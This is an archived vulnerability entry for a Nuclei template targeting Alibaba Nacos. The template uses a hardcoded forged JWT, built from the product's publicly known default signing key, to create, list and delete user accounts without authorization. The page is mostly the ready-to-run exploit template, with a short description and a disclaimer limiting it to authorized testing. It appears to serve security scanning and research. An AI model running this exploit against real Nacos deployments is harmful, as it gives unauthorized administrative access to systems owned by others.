---
title: 'nacos-create-user: Alibaba Nacos - Unauthorized Account Creation'
cve: ''
severity: 高危
type: ''
vendor: alibaba
product: Alibaba Nacos
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/nacos/nacos-create-user.yaml
biupoc_url: https://poc.biu.life/ti/GJMgwEEuz_gb9AEYjQJEfToqOsylLHXWHC6pnY5tveqPOi01m-JeBh2dbTqddvywx-ECenSxtNJrPb8NhuhXALoyzy8g3PNcE6m2XbY4KaSTn-f4
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/12508
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/nacos/nacos-create-user.yaml
- https://github.com/projectdiscovery/nuclei-templates/pull/8106
- https://github.com/projectdiscovery/nuclei-templates/issues/7963
---

# nacos-create-user: Alibaba Nacos - Unauthorized Account Creation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/GJMgwEEuz_gb9AEYjQJEfToqOsylLHXWHC6pnY5tveqPOi01m-JeBh2dbTqddvywx-ECenSxtNJrPb8NhuhXALoyzy8g3PNcE6m2XbY4KaSTn-f4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Alibaba Nacos
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Nacos uses a fixed JWT token key to authenticate users in the default configuration. Since Nacos is an open source project, the key is publicly known, so unauthorized attackers can use this fixed key to forge any user identity Log in to Nacos to manage and operate background interface functions.

## PoC

```yaml
id: nacos-create-user

info:
  name: Alibaba Nacos - Unauthorized Account Creation
  author: SleepingBag945
  severity: high
  description: |
    Nacos uses a fixed JWT token key to authenticate users in the default configuration. Since Nacos is an open source project, the key is publicly known, so unauthorized attackers can use this fixed key to forge any user identity Log in to Nacos to manage and operate background interface functions.
  reference:
    - https://github.com/zan8in/afrog/blob/main/v2/pocs/afrog-pocs/vulnerability/nacos-token-create-user.yaml
  classification:
    cpe: cpe:2.3:a:alibaba:nacos:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 3
    vendor: alibaba
    product: nacos
    shodan-query: title:"Nacos"
  tags: misconfig,nacos,unauth,bypass,instrusive,vuln

variables:
  token: "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJuYWNvcyIsImV4cCI6OTk5OTk5OTk5OTl9.-isk56R8NfioHVYmpj4oz92nUteNBCN3HRd0-Hfk76g"

http:
  - raw:
      - |
        POST /nacos/v1/auth/users/?username={{randstr_1}}&password={{randstr_2}}&accessToken={{token}} HTTP/1.1
        Host: {{Hostname}}

      - |
        GET /nacos/v1/auth/users?pageNo=1&pageSize=9&search=blur&accessToken={{token}} HTTP/1.1
        Host: {{Hostname}}

      - |
        DELETE /nacos/v1/auth/users/?username={{randstr_1}}&accessToken={{token}} HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - "status_code_1 == 200 && contains(body_1,'create user ok!')"
          - "status_code_3 == 200 && contains(body_3,'delete user ok!')"
        condition: and
# digest: 490a0046304402200d93a085de37a3a9c689c412393d1931e0aef0786279765ba63133e33bb838e202201d1a0ec3b1a51f2317b6732c752a7469e948177f0574839bdf58ad695176dc10:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nacos-create-user-alibaba-nacos-unauthorized-account-creation.yaml`](../../pocs/2025/2025_nacos-create-user-alibaba-nacos-unauthorized-account-creation.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/issues/12508
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/nacos/nacos-create-user.yaml
- https://github.com/projectdiscovery/nuclei-templates/pull/8106
- https://github.com/projectdiscovery/nuclei-templates/issues/7963
